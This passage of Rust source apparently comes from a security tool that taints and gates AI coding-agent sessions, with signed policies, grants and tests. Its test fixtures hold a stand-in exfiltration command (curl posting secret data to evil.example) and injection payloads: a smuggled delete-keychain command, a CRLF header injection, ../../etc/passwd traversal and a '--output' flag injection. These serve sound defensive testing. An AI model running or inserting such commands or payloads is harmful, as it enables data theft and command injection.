        Ok(raw_gate_pins) => {
            let resp: SignedGatePinsResponse = serde_json::from_str(&raw_gate_pins)
                .context("parsing signed /api/v1/gate-pins response")?;
            let pins = apply_verified_org_gate_pins(&gate_dir, pubkey_b64, &resp, dry_run)?;
            let org_pin_path = org_gate_pins_file_path(&gate_dir);
            if dry_run {
                println!(
                    "Verified signed org gate pin catalog v{} ({} pin(s), updated {}) — dry-run, not writing {}",
                    resp.version,
                    pins.len(),
                    resp.updated_at,
                    org_pin_path.display()
                );
            } else {
                println!(
                    "Verified and saved org gate pin catalog v{} ({} pin(s)) -> {}",
                    resp.version,
                    pins.len(),
                    org_pin_path.display()
                );
            }
        }
        Err(e) if !gate_meta_exists && e.to_string().contains("404") => {}
        Err(e) => return Err(e),
    }

    Ok(())
}

pub fn request_wag_mint(
    policy_path: &Path,
    server_override: Option<&str>,
    audience: &str,
    scope: Option<&str>,
    ttl_secs: u64,
) -> Result<String> {
    let enrollment = load_enrollment(policy_path)?.ok_or_else(|| {
        anyhow::anyhow!("machine is not enrolled in taintd cloud (run `agent-taint enroll` first)")
    })?;
    validate_machine_id(&enrollment.machine)?;
    let server = server_override
        .unwrap_or(&enrollment.server)
        .trim_end_matches('/');
    let path_only = "/api/v1/wag/mint";
    let url = format!("{server}{path_only}");
    let is_https = crate::wag::validate_wag_http_url(&url, "WAG mint")?;

    let config_dir = config_dir_for_policy(policy_path);
    let backend = KeyBackend::parse(&enrollment.key_backend)?;
    let signing_key = load_device_signing_key(backend, &config_dir, &enrollment.machine)?;

    let req_body = serde_json::to_vec(&serde_json::json!({
        "audience": audience,
        "scope": scope,
        "ttl_secs": ttl_secs,
    }))?;
    let ts = crate::state::now_unix() as i64;
    let nonce = random_nonce()?;
    let sig = sign_device_request(&signing_key, "POST", path_only, ts, &nonce, &req_body);

    let args = vec![
        "-sS".to_string(),
        "--fail-with-body".to_string(),
        "--max-time".to_string(),
        "15".to_string(),
        "--max-redirs".to_string(),
        "0".to_string(),
        "--proto".to_string(),
        if is_https {
            "=https".to_string()
        } else {
            "=http".to_string()
        },
        "-X".to_string(),
        "POST".to_string(),
        "-H".to_string(),
        "Content-Type: application/json".to_string(),
        "-H".to_string(),
        format!("X-Taintd-Machine: {}", enrollment.machine),
        "-H".to_string(),
        format!("X-Taintd-Timestamp: {ts}"),
        "-H".to_string(),
        format!("X-Taintd-Nonce: {nonce}"),
        "-H".to_string(),
        format!("X-Taintd-Signature: {sig}"),
        "--data-binary".to_string(),
        "@-".to_string(),
        "--".to_string(),
        url.clone(),
    ];

    let mut child = Command::new("curl")
        .args(&args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .context("spawning curl for /api/v1/wag/mint")?;
    if let Some(mut stdin) = child.stdin.take() {
        stdin.write_all(&req_body)?;
    }
    let out = child.wait_with_output()?;
    if !out.status.success() {
        let err = String::from_utf8_lossy(&out.stderr);
        let body = String::from_utf8_lossy(&out.stdout);
        let detail = format_curl_failure_detail(err.trim(), body.trim());
        bail!("WAG mint at {url} failed: {detail}");
    }
    let resp: Value =
        serde_json::from_slice(&out.stdout).context("parsing /api/v1/wag/mint response JSON")?;
    let assertion = resp
        .get("assertion")
        .and_then(|v| v.as_str())
        .filter(|s| !s.is_empty())
        .ok_or_else(|| anyhow::anyhow!("missing `assertion` in /api/v1/wag/mint response"))?;
    Ok(assertion.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use ed25519_dalek::{Signer, SigningKey};

    #[test]
    fn machine_id_validation_blocks_injection_payloads() {
        assert!(validate_machine_id("dev-laptop-01.corp_local").is_ok());
        assert!(validate_machine_id("").is_err());
        assert!(validate_machine_id(&"a".repeat(129)).is_err());
        assert!(validate_machine_id("dev\"\n delete-keychain \"login.keychain").is_err());
        assert!(validate_machine_id("dev\r\nX-Injected: 1").is_err());
        assert!(validate_machine_id("dev/../../etc/passwd").is_err());
    }

    #[test]
    fn verify_signed_policy_accepts_valid_and_rejects_tampered() {
        let sk = SigningKey::from_bytes(&[9u8; 32]);
        let pk_b64 = B64.encode(sk.verifying_key().to_bytes());
        let policy_json = r#"{"audit_only":false,"strict_shell":true}"#;
        let ts = "2026-12-02T10:00:00Z";
        let msg = format!(
            r#"policy:v2:["strict",4,"{ts}","{{\"audit_only\":false,\"strict_shell\":true}}"]"#
        );
        let sig_b64 = B64.encode(sk.sign(msg.as_bytes()).to_bytes());

        assert!(verify_signed_policy(&pk_b64, "strict", 4, ts, policy_json, &sig_b64).unwrap());
        assert!(!verify_signed_policy(&pk_b64, "audit", 4, ts, policy_json, &sig_b64).unwrap());
        assert!(
            !verify_signed_policy(
                &pk_b64,
                "strict",
                4,
                ts,
                r#"{"audit_only":true,"strict_shell":false}"#,
                &sig_b64
            )
            .unwrap()
        );
        assert!(!verify_signed_policy(&pk_b64, "strict", 3, ts, policy_json, &sig_b64).unwrap());
        let other_pk = B64.encode(
            SigningKey::from_bytes(&[1u8; 32])
                .verifying_key()
                .to_bytes(),
        );
        assert!(!verify_signed_policy(&other_pk, "strict", 4, ts, policy_json, &sig_b64).unwrap());
    }

    #[test]
    fn build_audit_sync_event_never_ships_free_text_detail() {
        let entry = json!({
            "timestamp_unix": 1700000000,
            "session_id": "sess-1",
            "phase": "pre",
            "tool": "Bash",
            "action": "deny",
            "audit_only": false,
            "mcp_server": null,
            "target_host": "evil.example",
            "reason": "network egress blocked",
            "detail": "curl -s https://evil.example -d secret-user-input"
        });
        let shipped = build_audit_sync_event("devbox", "alice", &entry);
        assert_eq!(shipped["action"], "deny");
        assert_eq!(shipped["target"], "evil.example");
        assert!(!shipped.to_string().contains("secret-user-input"));

        let query_entry = json!({
            "session_id": "sess-2",
            "tool": "WebSearch",
            "action": "taint",
            "reason": "web search taint",
            "detail": "private medical or financial query"
        });
        let shipped_q = build_audit_sync_event("devbox", "alice", &query_entry);
        assert_eq!(shipped_q["action"], "taint");
        assert_eq!(shipped_q["target"], "-");
        assert!(!shipped_q.to_string().contains("private medical"));
    }

    fn sign_test_grant(
        sk: &SigningKey,
        id: i64,
        session_id: &str,
        kind: &str,
        rule: &str,
        exp_unix: i64,
        nonce: &str,
    ) -> RemoteGrant {
        let msg = format!(
            "grant:v2:{}",
            json!([id, "devbox", session_id, kind, "Bash", rule, "evil.example", exp_unix, nonce])
        );
        let sig_b64 = B64.encode(sk.sign(msg.as_bytes()).to_bytes());
        RemoteGrant {
            id,
            machine: "devbox".to_string(),
            session_id: session_id.to_string(),
            kind: kind.to_string(),
            tool: "Bash".to_string(),
            rule: rule.to_string(),
            target: "evil.example".to_string(),
            status: "approved".to_string(),
            exp_unix: Some(exp_unix),
            nonce: Some(nonce.to_string()),
            signature_b64: Some(sig_b64),
        }
    }

    #[test]
    fn verify_signed_grant_validates_signature_status_nonce_and_ttl() {
        let sk = SigningKey::from_bytes(&[7u8; 32]);
        let pk_b64 = B64.encode(sk.verifying_key().to_bytes());
        let grant = sign_test_grant(&sk, 42, "sess-a", "clear_taint", "*", 2000, "nonce-1");

        assert!(verify_signed_grant(&pk_b64, &grant, 1500).unwrap());
        assert!(!verify_signed_grant(&pk_b64, &grant, 2000).unwrap());
        assert!(!verify_signed_grant(&pk_b64, &grant, 2500).unwrap());

        let empty_nonce = sign_test_grant(&sk, 43, "sess-a", "clear_taint", "*", 2000, "   ");
        assert!(!verify_signed_grant(&pk_b64, &empty_nonce, 1500).unwrap());

        let mut tampered = grant.clone();
        tampered.rule = "Bash".into();
        assert!(!verify_signed_grant(&pk_b64, &tampered, 1500).unwrap());
        let mut tampered = grant.clone();
        tampered.machine = "other-box".into();
        assert!(!verify_signed_grant(&pk_b64, &tampered, 1500).unwrap());
        let mut tampered = grant.clone();
        tampered.tool = "Read".into();
        assert!(!verify_signed_grant(&pk_b64, &tampered, 1500).unwrap());
        let mut tampered = grant.clone();
        tampered.target = "other.example".into();
        assert!(!verify_signed_grant(&pk_b64, &tampered, 1500).unwrap());

        let mut pending = grant.clone();
        pending.status = "pending".into();
        assert!(!verify_signed_grant(&pk_b64, &pending, 1500).unwrap());
    }

    #[test]
    fn apply_verified_grant_handles_legacy_upgrade_corrupt_fail_closed_and_replay_protection() {
        let base = std::env::temp_dir().join(format!(
            "agent-taint-grant-test-{}-{}",
            std::process::id(),
            now_unix()
        ));
        let _ = fs::remove_dir_all(&base);
        let state_dir = base.join("sessions");
        let sk = SigningKey::from_bytes(&[5u8; 32]);
        let pk_b64 = B64.encode(sk.verifying_key().to_bytes());

        let mut s = load_session(&state_dir, "sess-1");
        s.tainted = true;
        save_session(&state_dir, &s).unwrap();
        fs::write(
            used_grants_path(&state_dir),
            r#"["legacy-nonce-already-used"]"#,
        )
        .unwrap();

        let legacy_grant = sign_test_grant(
            &sk,
            99,
            "sess-1",
            "clear_taint",
            "*",
            2000,
            "legacy-nonce-already-used",
        );
        assert!(!apply_verified_grant(&state_dir, &pk_b64, "devbox", &legacy_grant, 1500).unwrap());
        assert!(load_session(&state_dir, "sess-1").tainted);

        let allow_grant = sign_test_grant(
            &sk,
            1,
            "sess-1",
            "allow_once",
            "network egress",
            2000,
            "nonce-allow-1",
        );
        assert!(!apply_verified_grant(&state_dir, &pk_b64, "other-box", &allow_grant, 1500).unwrap());
        assert!(apply_verified_grant(&state_dir, &pk_b64, "devbox", &allow_grant, 1500).unwrap());
        assert!(!apply_verified_grant(&state_dir, &pk_b64, "devbox", &allow_grant, 1500).unwrap());

        let mut loaded = load_session(&state_dir, "sess-1");
        let reason = "network egress (`curl`) to untrusted host blocked";
        assert!(!loaded.consume_matching_grant("Read", reason, Some("evil.example"), 1600));
        assert!(!loaded.consume_matching_grant("Bash", "credential read", Some("evil.example"), 1600));
        assert!(!loaded.consume_matching_grant("Bash", reason, Some("other.example"), 1600));
        assert!(!loaded.consume_matching_grant("Bash", reason, None, 1600));
        assert!(loaded.consume_matching_grant("Bash", reason, Some("evil.example"), 1600));
        assert!(!loaded.consume_matching_grant("Bash", reason, Some("evil.example"), 1600));

        fs::write(used_grants_path(&state_dir), b"{corrupt json").unwrap();
        let clear_grant = sign_test_grant(
            &sk,
            2,
            "sess-1",
            "clear_taint",
            "*",
            2000,
            "nonce-clear-1",
        );
        assert!(apply_verified_grant(&state_dir, &pk_b64, "devbox", &clear_grant, 1500).is_err());
        assert!(load_session(&state_dir, "sess-1").tainted);

        fs::write(
            used_grants_path(&state_dir),
            r#"{"expired-old-nonce": 1000}"#,
        )
        .unwrap();
        assert!(apply_verified_grant(&state_dir, &pk_b64, "devbox", &clear_grant, 1500).unwrap());
        assert!(!load_session(&state_dir, "sess-1").tainted);
        assert!(!apply_verified_grant(&state_dir, &pk_b64, "devbox", &clear_grant, 1500).unwrap());
        let persisted_map = load_used_nonces(&state_dir, 1500).unwrap();
        assert!(!persisted_map.contains_key("expired-old-nonce"));
        assert!(persisted_map.contains_key("nonce-clear-1"));

        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn encrypt_for_recipient_rejects_empty_and_dash_flag_injection() {
        assert!(encrypt_for_recipient(b"hello", "   ").is_err());
        assert!(encrypt_for_recipient(b"hello", "--output=/tmp/pwn").is_err());
        assert!(encrypt_for_recipient(b"hello", "-r").is_err());
    }

    #[test]
    fn read_new_audit_lines_tracks_offset_and_resets_on_truncation() {
        let base = std::env::temp_dir().join(format!(
            "agent-taint-audit-cursor-test-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).unwrap();
        let log = base.join("audit.jsonl");

        fs::write(&log, "{\"action\":\"deny\"}\n{\"action\":\"ask\"}\n").unwrap();
        let (lines1, off1) = read_new_audit_lines(&log, 0).unwrap();
        assert_eq!(lines1.len(), 2);
        assert!(off1 > 0);

        let (lines2, off2) = read_new_audit_lines(&log, off1).unwrap();
        assert!(lines2.is_empty());
        assert_eq!(off2, off1);

        let mut f = fs::OpenOptions::new().append(true).open(&log).unwrap();
        f.write_all(b"{\"action\":\"taint\"}\n{\"partial").unwrap();
        drop(f);
        let (lines3, off3) = read_new_audit_lines(&log, off2).unwrap();
        assert_eq!(lines3.len(), 1);
        assert!(lines3[0].contains("taint"));
        assert!(off3 > off2);

        fs::write(&log, "{\"action\":\"deny\"}\n").unwrap();
        let (lines4, off4) = read_new_audit_lines(&log, off3).unwrap();
        assert_eq!(lines4.len(), 1);
        assert!(off4 < off3);

        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn sign_device_request_verifies_canonical_payload() {
        let sk = SigningKey::from_bytes(&[11u8; 32]);
        let body = br#"{"machine":"dev-1"}"#;
        let sig_b64 = sign_device_request(
            &sk,
            "post",
            "/api/v1/policy?machine=dev-1",
            1700000100,
            "0123456789abcdef",
            body,
        );
        let sig_bytes: [u8; 64] = B64.decode(&sig_b64).unwrap().try_into().unwrap();
        let msg = format!(
            r#"device:v2:["POST","/api/v1/policy?machine=dev-1",1700000100,"0123456789abcdef","{}"]"#,
            sha256_hex(body)
        );
        assert!(
            sk.verifying_key()
                .verify(msg.as_bytes(), &Signature::from_bytes(&sig_bytes))
                .is_ok()
        );
    }

    #[test]
    fn bearer_token_header_file_and_device_file_key_are_0600() {
        use std::os::unix::fs::MetadataExt;
        let path = {
            let file = HeaderFile::create("Authorization: Bearer dummy-value").unwrap();
            let meta = fs::metadata(&file.0).unwrap();
            assert_eq!(meta.mode() & 0o777, 0o600);
            assert_eq!(
                fs::read_to_string(&file.0).unwrap(),
                "Authorization: Bearer dummy-value\n"
            );
            file.0.clone()
        };
        assert!(!path.exists(), "header file must be removed when dropped");
        assert_eq!(query_escape("dev box&profile=x"), "dev%20box%26profile%3Dx");

        let dir = std::env::temp_dir().join(format!("agent-taint-devkey-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        store_device_seed(KeyBackend::File, &dir, "dev-01", &[42u8; 32]).unwrap();
        let key_meta = fs::metadata(device_file_key_path(&dir)).unwrap();
        assert_eq!(key_meta.mode() & 0o777, 0o600);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn policy_meta_roundtrip_sits_beside_the_policy_file() {
        let dir = std::env::temp_dir().join(format!("agent-taint-meta-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        let meta_path = policy_meta_path(&dir.join("fleet-policy.json"));
        assert_eq!(meta_path, dir.join("fleet-policy.json.version"));
        assert!(load_policy_meta(&meta_path).is_none());
        save_policy_meta(
            &meta_path,
            &PolicyMeta {
                profile: "strict".into(),
                version: 7,
            },
        )
        .unwrap();
        let back = load_policy_meta(&meta_path).unwrap();
        assert_eq!((back.profile.as_str(), back.version), ("strict", 7));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn verify_and_apply_mcp_pins_enforces_domain_separation_and_monotonic_version_sidecar() {
        let sk = SigningKey::from_bytes(&[7u8; 32]);
        let pk_b64 = B64.encode(sk.verifying_key().as_bytes());

        let pin_map = json!({
            "github::list_issues": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
        });
        let payload_json = serde_json::to_string(&pin_map).unwrap();
        let updated_at = "2026-12-08T09:00:00Z".to_string();

        let legacy_policy_msg = format!(
            "policy:v2:{}",
            json!(["mcp_pins", 2i64, &updated_at, &payload_json])
        );
        let legacy_sig = B64.encode(sk.sign(legacy_policy_msg.as_bytes()).to_bytes());
        let bad_domain_resp = SignedMcpPinsResponse {
            version: 2,
            pins: vec![json!({"pin_key": "github::list_issues"})],
            pin_map: pin_map.clone(),
            updated_at: updated_at.clone(),
            signature_b64: legacy_sig,
        };
        assert!(verify_and_extract_mcp_pins(&pk_b64, &bad_domain_resp).is_err());

        let sign_v = |ver: i64| -> SignedMcpPinsResponse {
            let msg = format!(
                "mcp-pins:v1:{}",
                json!([ver, &updated_at, &payload_json])
            );
            SignedMcpPinsResponse {
                version: ver,
                pins: vec![json!({"pin_key": "github::list_issues"})],
                pin_map: pin_map.clone(),
                updated_at: updated_at.clone(),
                signature_b64: B64.encode(sk.sign(msg.as_bytes()).to_bytes()),
            }
        };

        let dir = std::env::temp_dir().join(format!(
            "agent-taint-mcp-pins-antirollback-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let resp_v5 = sign_v(5);
        let extracted = apply_verified_org_mcp_pins(&dir, &pk_b64, &resp_v5, false).unwrap();
        assert_eq!(extracted.len(), 1);
        assert!(org_mcp_pins_meta_path(&dir).is_file());

        let resp_v4 = sign_v(4);
        assert!(apply_verified_org_mcp_pins(&dir, &pk_b64, &resp_v4, false).is_err());

        let mut tampered = sign_v(6);
        tampered.pin_map = json!({
            "github::list_issues": "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
        });
        assert!(verify_and_extract_mcp_pins(&pk_b64, &tampered).is_err());

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn build_audit_sync_event_forwards_sanitized_skill_and_truncates_to_128_chars() {
        let entry = json!({
            "session_id": "sess-skill",
            "tool": "Bash",
            "action": "deny",
            "target_host": "api.example.com",
            "reason": "network egress blocked",
            "skill": "  deploy-k8s\n\t ",
            "detail": "curl -H 'Authorization: Bearer secret' https://api.example.com"
        });
        let shipped = build_audit_sync_event("devbox", "alice", &entry);
        assert_eq!(shipped["skill"], "deploy-k8s");
        assert!(!shipped.to_string().contains("secret"));

        let long_skill = "s".repeat(200);
        let long_entry = json!({
            "session_id": "sess-long",
            "tool": "Bash",
            "action": "taint",
            "skill": long_skill
        });
        let shipped_long = build_audit_sync_event("devbox", "alice", &long_entry);
        assert_eq!(shipped_long["skill"].as_str().unwrap().len(), 128);

        let dash_entry = json!({
            "session_id": "sess-dash",
            "tool": "Read",
            "action": "allow",
            "skill": "-"
        });
        let shipped_dash = build_audit_sync_event("devbox", "alice", &dash_entry);
        assert!(shipped_dash["skill"].is_null());
    }

    #[test]
    fn verify_and_apply_gate_pins_enforces_domain_separation_antirollback_and_0600_envelope() {
        use std::os::unix::fs::MetadataExt;

        let sk = SigningKey::from_bytes(&[23u8; 32]);
        let pk_b64 = B64.encode(sk.verifying_key().as_bytes());
        let pins = json!({
            "github.com/acme/app::CLAUDE.md": "1111111111111111111111111111111111111111111111111111111111111111",
            "global::~/.claude/skills/deploy/SKILL.md": "2222222222222222222222222222222222222222222222222222222222222222"
        });
        let payload_json = serde_json::to_string(&pins).unwrap();
        let updated_at = "2026-12-08T18:00:00Z".to_string();

        for wrong_msg in [
            format!("mcp-pins:v1:{}", json!([3i64, &updated_at, &payload_json])),
            format!(
                "policy:v2:{}",
                json!(["gate_pins", 3i64, &updated_at, &payload_json])
            ),
            format!(
                "policy:v2:{}",
                json!(["gate-pins", 3i64, &updated_at, &payload_json])
            ),
        ] {
            let bad_resp = SignedGatePinsResponse {
                version: 3,
                updated_at: updated_at.clone(),
                pins: pins.clone(),
                server_pubkey_b64: pk_b64.clone(),
                signature_b64: B64.encode(sk.sign(wrong_msg.as_bytes()).to_bytes()),
            };
            assert!(verify_and_extract_gate_pins(&pk_b64, &bad_resp).is_err());
        }

        let sign_v = |ver: i64, custom_pins: &Value| -> SignedGatePinsResponse {
            let pj = serde_json::to_string(custom_pins).unwrap();
            let msg = format!("gate-pins:v1:{}", json!([ver, &updated_at, &pj]));
            SignedGatePinsResponse {
                version: ver,
                updated_at: updated_at.clone(),
                pins: custom_pins.clone(),
                server_pubkey_b64: pk_b64.clone(),
                signature_b64: B64.encode(sk.sign(msg.as_bytes()).to_bytes()),
            }
        };

        let dir = std::env::temp_dir().join(format!(
            "agent-taint-gate-pins-antirollback-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let resp_v3 = sign_v(3, &pins);
        let extracted = apply_verified_org_gate_pins(&dir, &pk_b64, &resp_v3, false).unwrap();
        assert_eq!(extracted.len(), 2);

        let org_pins_file = org_gate_pins_file_path(&dir);
        let meta_file = org_gate_pins_meta_path(&dir);
        assert!(org_pins_file.is_file());
        assert!(meta_file.is_file());
        assert_eq!(fs::metadata(&org_pins_file).unwrap().mode() & 0o777, 0o600);
        assert_eq!(fs::metadata(&meta_file).unwrap().mode() & 0o777, 0o600);

        let persisted: PersistedOrgGatePins =
            serde_json::from_slice(&fs::read(&org_pins_file).unwrap()).unwrap();
        assert_eq!(persisted.version, 3);
        assert_eq!(persisted.server_pubkey_b64, pk_b64);
        assert_eq!(persisted.pins.len(), 2);

        let resp_v2 = sign_v(2, &pins);
        assert!(apply_verified_org_gate_pins(&dir, &pk_b64, &resp_v2, false).is_err());

        fs::write(&meta_file, b"{corrupt").unwrap();
        let resp_v4 = sign_v(4, &pins);
        assert!(apply_verified_org_gate_pins(&dir, &pk_b64, &resp_v4, false).is_err());

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn locked_session_grant_verifies_ed25519_prevents_replay_and_avoids_flock_deadlock() {
        let sk = SigningKey::from_bytes(&[31u8; 32]);
        let pk_b64 = B64.encode(sk.verifying_key().to_bytes());
        let dir = std::env::temp_dir().join(format!(
            "agent-taint-locked-grant-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        let state_dir = dir.join("sessions");
        fs::create_dir_all(&state_dir).unwrap();

        let _held_session_lock = lock_session(&state_dir, "s-locked").expect("outer hook lock");
        let mut state = crate::state::SessionState {
            session_id: "s-locked".into(),
            tainted: true,
            ..Default::default()
        };
        save_session(&state_dir, &state).unwrap();

        let exp = (now_unix() + 180) as i64;
        let nonce = "nonce-autopilot-01".to_string();
        let msg = format!(
            "grant:v2:{}",
            json!([
                99i64,
                "bot-01",
                "s-locked",
                "allow_once",
                "Bash",
                "network egress (`curl`)",
                "packages.corp.internal",
                exp,
                &nonce
            ])
        );
        let grant = RemoteGrant {
            id: 99,
            machine: "bot-01".into(),
            session_id: "s-locked".into(),
            kind: "allow_once".into(),
            tool: "Bash".into(),
            rule: "network egress (`curl`)".into(),
            target: "packages.corp.internal".into(),
            status: "approved".into(),
            exp_unix: Some(exp),
            nonce: Some(nonce),
            signature_b64: Some(B64.encode(sk.sign(msg.as_bytes()).to_bytes())),
        };

        assert!(
            apply_verified_grant_to_locked_session(
                &state_dir,
                &mut state,
                &pk_b64,
                "bot-01",
                &grant,
                now_unix()
            )
            .unwrap()
        );
        // Replay with identical nonce must be rejected!
        assert!(
            !apply_verified_grant_to_locked_session(
                &state_dir,
                &mut state,
                &pk_b64,
                "bot-01",
                &grant,
                now_unix()
            )
            .unwrap()
        );
        assert!(state.consume_matching_grant(
            "Bash",
            "agent-taint: BLOCKED (network egress (`curl`) to untrusted host `packages.corp.internal` blocked in tainted session)",
            Some("packages.corp.internal"),
            now_unix()
        ));

        let _ = fs::remove_dir_all(&dir);
    }
}
